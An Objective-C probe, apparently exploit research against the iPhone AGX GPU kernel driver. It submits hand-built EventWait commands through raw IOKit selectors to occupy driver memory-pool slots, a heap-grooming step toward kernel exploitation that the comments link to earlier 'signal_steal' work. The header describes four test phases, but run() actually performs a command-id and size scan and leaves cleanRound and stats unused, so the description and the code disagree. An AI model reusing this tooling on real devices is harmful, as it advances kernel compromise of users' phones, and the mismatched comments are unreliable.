// pool_clean — verify the CLEAN pool-ctx occupancy recipe on iPhone Air (T8150).
//
// Background (why this probe exists):
//   Session 17 pinned a core contradiction: on all known paths "occupying a
//   context slot" and "staying clean" were mutually exclusive.
//     - type 1 SignalEvent executes cleanly but AGXBlockFence::prepare never
//       calls pool_alloc, so it does NOT occupy a slot.
//     - Metal AGXCL replay occupies a slot but faults every time (v16 oracle).
//     - The only block-independent allocator (AGXPerfCtrSampler vt+0xb0,
//       0x856fb94) is reachable only via selectors gated by the private
//       entitlement com.apple.private.agx.performance-spi.
//
//   Public work (rowanwang67/sptm-uat-tlbi-race-analysis, 2026-12-29) resolved
//   this on A15 via a DIFFERENT command: the event-WAIT command 65540 (0x10004).
//   Its handler sub_17F224 begins with:
//       if (current_event_value >= threshold) { unlock_event(); return 1; }
//   so:
//     - pre-satisfied threshold  -> early return, NO descriptor, NO pool_alloc
//                                   (a FALSE pressure source, 4-41us)
//     - threshold == -1          -> real pool_alloc, but the GPU wait never
//                                   satisfies -> timeout -> Channel error ->
//                                   GPURestart + "Deny submissions" blacklist
//     - CLEAN RECIPE: threshold T strictly ABOVE the current event value, then
//       immediately signal T after submit. Real pool_alloc, microsecond wait.
//       Reported 23,320 submits with 0 Channel error / 0 GPURestart / 0 Deny,
//       and bimodal latency (fast 8-17us vs slow 50-180us) matching
//       Gart+488 != -1 fast path vs re-bind through SPTM EP10.
//
//   THIS PROBE PORTS THAT RECIPE TO T8150 / G18P AND VERIFIES IT INDEPENDENTLY.
//   We do NOT take the public claim on faith. Three things must be proven here:
//     (1) the command is accepted on G18P (kr=0, o0=0),
//     (2) it is CLEAN (recoveryCount delta == 0),
//     (3) it ACTUALLY OCCUPIES A SLOT — proven by the bimodal latency signature
//         plus a deliberate contrast against the pre-satisfied no-op, which
//         must be measurably FASTER. Without (3) we would repeat the exact
//         mistake the public writeup corrected.
//
// Phases:
//   P0 control : pre-satisfied threshold (expect fast no-op, proves early-exit)
//   P1 clean   : stepping threshold + immediate signal, N rounds on 1 conn
//   P2 scale   : many connections each doing stepping rounds (pool pressure)
//   P3 contrast: threshold = -1 on ONE conn, ONE submit, then immediately
//                signal a huge value to rescue it before the GPU times out.
//                This is the "does it really occupy" positive control.
//                Guarded: single submit only, never burst (burst = blacklist).
//
// Hard constraints: pure userspace, no KRW, no private entitlement, never
// resubmit a victim GART, background queue + _exit(0), device stays 24A437.

#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <time.h>
#include <mach/mach.h>

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

static double nowUs(void) {
    struct timespec ts; clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1e6 + ts.tv_nsec / 1e3;
}

// Userspace GPU-restart oracle (Session 16). Works over network pairing.
static uint64_t readRecoveryCount(void) {
    io_service_t acc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!acc) return UINT64_MAX;
    uint64_t val = UINT64_MAX;
    CFTypeRef v = IORegistryEntryCreateCFProperty(acc, CFSTR("PerformanceStatistics"), kCFAllocatorDefault, 0);
    if (v) {
        NSDictionary* d = (__bridge_transfer NSDictionary*)v;
        NSNumber* n = d[@"recoveryCount"];
        if (n) val = n.unsignedLongLongValue;
    }
    IOObjectRelease(acc);
    return val;
}

struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;      // shmem SIDs: A = kernelCommand (S1), B = segmentList (S2)
    uint64_t vaA, vaB;        // CPU-writable aliases
    uint32_t eid;             // event port read from MTLSharedEvent+8 (proven path)
    uint64_t k;               // strictly increasing step counter
};

// sel 6 (queue) -> sel 14 (notif queue) -> sel 24 (bind) -> sel 12 x2 (shmem).
// Sequence already proven on this device by signal_steal.
static int openRaw(io_service_t svc, RawConn* rc) {
    memset(rc, 0, sizeof(*rc));
    if (IOServiceOpen(svc, mach_task_self(), 1, &rc->c) != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    if (rc->ridA == rc->ridB) return -2;   // must be two DISTINCT shmems
    rc->k = 0;
    return 0;
}

// Event handle: read the port straight out of MTLSharedEvent+8. This is the
// path already PROVEN on this device by signal_steal (Session 16), so we do not
// need sel 28 (whose ABI is undocumented and failed on G18P).
// Signalling is done from the CPU via MTLSharedEvent.signaledValue, which is
// exactly the "immediately signal T after submit" step of the recipe.
static id<MTLSharedEvent> g_evs[64];
static int g_evIdx = 0;

static int createEvent(RawConn* rc, id<MTLDevice> dev) {
    if (g_evIdx >= 64) return -1;
    id<MTLSharedEvent> ev = [dev newSharedEvent];
    if (!ev) return -1;
    g_evs[g_evIdx] = ev;
    uint32_t port = *(uint32_t*)((char*)(__bridge void*)ev + 8);
    if (!port) return -1;
    rc->eid = port;
    // stash the index so signalEvent can find the object
    rc->k = 0;
    g_evIdx++;
    return 0;
}

// Signal via the Metal object (CPU-side), matching the recipe's "sel 30 {eid,T}"
// step. We keep the MTLSharedEvent pointer in a parallel array indexed by the
// order of creation; RawConn stores its port, so look it up by port.
static kern_return_t signalEvent(RawConn* rc, uint64_t value) {
    for (int i = 0; i < g_evIdx; i++) {
        id<MTLSharedEvent> ev = g_evs[i];
        if (!ev) continue;
        uint32_t p = *(uint32_t*)((char*)(__bridge void*)ev + 8);
        if (p == rc->eid) { ev.signaledValue = value; return KERN_SUCCESS; }
    }
    return KERN_FAILURE;
}

// Build the 24-byte EventWait (65540) kernel command in S1, and a kind-1
// segment directory in S2 pointing at it.
//   S1: {u32 cmd=65540, u32 size=0x18, u32 eid, u32 pad, u64 threshold}
//   S2: {+8 n=1, +0xc ctrl=0xC0000001, +0x10 start=0, +0x14 end=0x18}
// Layout mirrors the PROVEN SignalEvent recipe (same 24B header shape), with
// op 3 -> 65540 and value -> threshold.
static void buildWait(RawConn* rc, uint64_t threshold) {
    uint8_t* a = (uint8_t*)rc->vaA;
    memset(a, 0, 0x1000);
    *(uint32_t*)(a + 0)  = 65540;      // 0x10004 EventWait
    *(uint32_t*)(a + 4)  = 0x18;       // command_size = 24
    *(uint32_t*)(a + 8)  = rc->eid;
    *(uint32_t*)(a + 12) = 0;
    *(uint64_t*)(a + 16) = threshold;  // <-- the field the recipe steps
    uint8_t* b = (uint8_t*)rc->vaB;
    memset(b, 0, 0x1000);
    *(uint32_t*)(b + 8)    = 1;
    *(uint32_t*)(b + 12)   = 0xc0000001;
    *(uint32_t*)(b + 0x10) = 0;
    *(uint32_t*)(b + 0x14) = 0x18;
}

struct SubmitRes { kern_return_t kr; uint64_t o0; double us; };

static SubmitRes submitWait(RawConn* rc, uint64_t threshold) {
    buildWait(rc, threshold);
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40};
    uint64_t so[1] = {0}; uint32_t soc = 1;
    double t0 = nowUs();
    kern_return_t kr = IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    double t1 = nowUs();
    SubmitRes r = { kr, so[0], t1 - t0 };
    return r;
}

// One clean round: step threshold above current event value, submit, signal.
static SubmitRes cleanRound(RawConn* rc) {
    rc->k += 1;
    uint64_t T = rc->k * 0x1000;
    SubmitRes r = submitWait(rc, T);
    signalEvent(rc, T);     // immediate signal -> GPU wait satisfies in microseconds
    return r;
}

static void stats(const char* tag, double* v, int n) {
    if (n <= 0) { logline("[%s] no samples\n", tag); return; }
    double mn = v[0], mx = v[0], sum = 0;
    for (int i = 0; i < n; i++) { if (v[i] < mn) mn = v[i]; if (v[i] > mx) mx = v[i]; sum += v[i]; }
    // bimodality: count fast (<30us) vs slow (>60us)
    int fast = 0, slow = 0, mid = 0;
    for (int i = 0; i < n; i++) {
        if (v[i] < 30) fast++;
        else if (v[i] > 60) slow++;
        else mid++;
    }
    logline("[%s] n=%d min=%.1fus max=%.1fus avg=%.1fus | fast(<30us)=%d mid=%d slow(>60us)=%d\n",
            tag, n, mn, mx, sum / n, fast, mid, slow);
}


static void run(void) {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    lf = fopen([[docs stringByAppendingPathComponent:@"cmd_scan.log"] UTF8String], "w");
    logline("CMD_SCAN begin — which kernel command ids does G18P accept?\n");
    id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
    if (!dev) { logline("no Metal\n"); fclose(lf); _exit(1); }
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!svc) { logline("no svc\n"); fclose(lf); _exit(1); }
    uint64_t r0 = readRecoveryCount();
    logline("recovery baseline=%llu\n", (unsigned long long)r0);

    RawConn rc;
    if (openRaw(svc, &rc) != 0) { logline("openRaw fail\n"); fclose(lf); _exit(1); }
    if (createEvent(&rc, dev) != 0) { logline("event fail\n"); fclose(lf); _exit(1); }
    logline("conn qid=%llu ridA=%u ridB=%u port=%u\n",
            (unsigned long long)rc.qid, rc.ridA, rc.ridB, rc.eid);

    // Baseline: op=3 SignalEvent is PROVEN to work. Confirm the harness is sane.
    buildWait(&rc, 0);
    *(uint32_t*)((uint8_t*)rc.vaA + 0) = 3;
    *(uint64_t*)((uint8_t*)rc.vaA + 16) = 4242;
    {
        uint8_t rec[0x40]={0}; *(uint32_t*)rec=rc.ridA; *(uint32_t*)(rec+4)=rc.ridB;
        uint64_t si[4]={rc.qid,0,1,0x40}; uint64_t so[1]={0}; uint32_t soc=1;
        kern_return_t kr=IOConnectCallMethod(rc.c,25,si,4,rec,0x40,so,&soc,NULL,NULL);
        logline("BASELINE op=3 size=0x18: kr=%#x o0=%llu (expect o0=0)\n", kr,(unsigned long long)so[0]);
    }

    // Scan candidate ids with size 0x18 and the same 24B shape.
    const uint32_t ids[] = {0,1,2,3,4,5,6,7,8,9,10,
                            65536,65537,65538,65539,65540,65541,65542,65543,65544,
                            0x10004,0x10005,0x20000,0x20001};
    const int NI = sizeof(ids)/sizeof(ids[0]);
    for (int i=0;i<NI;i++) {
        buildWait(&rc, 0x1000);
        *(uint32_t*)((uint8_t*)rc.vaA + 0) = ids[i];
        uint8_t rec[0x40]={0}; *(uint32_t*)rec=rc.ridA; *(uint32_t*)(rec+4)=rc.ridB;
        uint64_t si[4]={rc.qid,0,1,0x40}; uint64_t so[1]={0}; uint32_t soc=1;
        double t0=nowUs();
        kern_return_t kr=IOConnectCallMethod(rc.c,25,si,4,rec,0x40,so,&soc,NULL,NULL);
        double el=nowUs()-t0;
        logline("id=%6u (%#x) size=0x18 -> kr=%#x o0=%llu %.1fus%s\n",
                ids[i],ids[i],kr,(unsigned long long)so[0],el,
                (kr==0 && so[0]==0)?"   <== ACCEPTED":"");
        signalEvent(&rc, 0x1000);
        usleep(4000);
    }

    // For 65540 specifically, sweep command_size to find the accepted length.
    logline("--- size sweep for id=65540 ---\n");
    const uint32_t sizes[] = {8,0x10,0x18,0x20,0x28,0x30,0x38,0x40};
    for (int i=0;i<8;i++) {
        uint32_t sz=sizes[i];
        uint8_t* a=(uint8_t*)rc.vaA; memset(a,0,0x1000);
        *(uint32_t*)(a+0)=65540; *(uint32_t*)(a+4)=sz;
        *(uint32_t*)(a+8)=rc.eid; *(uint64_t*)(a+16)=0x1000;
        uint8_t* b=(uint8_t*)rc.vaB; memset(b,0,0x1000);
        *(uint32_t*)(b+8)=1; *(uint32_t*)(b+12)=0xc0000001;
        *(uint32_t*)(b+0x10)=0; *(uint32_t*)(b+0x14)=sz;
        uint8_t rec[0x40]={0}; *(uint32_t*)rec=rc.ridA; *(uint32_t*)(rec+4)=rc.ridB;
        uint64_t si[4]={rc.qid,0,1,0x40}; uint64_t so[1]={0}; uint32_t soc=1;
        kern_return_t kr=IOConnectCallMethod(rc.c,25,si,4,rec,0x40,so,&soc,NULL,NULL);
        logline("id=65540 size=%#x end=%#x -> kr=%#x o0=%llu%s\n",
                sz,sz,kr,(unsigned long long)so[0],(kr==0&&so[0]==0)?"   <== ACCEPTED":"");
        signalEvent(&rc,0x1000);
        usleep(4000);
    }
    uint64_t r1=readRecoveryCount();
    logline("FINAL recovery=%llu delta=%lld\n",(unsigned long long)r1,(long long)(r1-r0));
    logline("CMD_SCAN done\n");
    fclose(lf); _exit(0);
}

int main(int argc, char** argv) {
    @autoreleasepool {
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{ run(); });
        dispatch_main();
    }
    return 0;
}
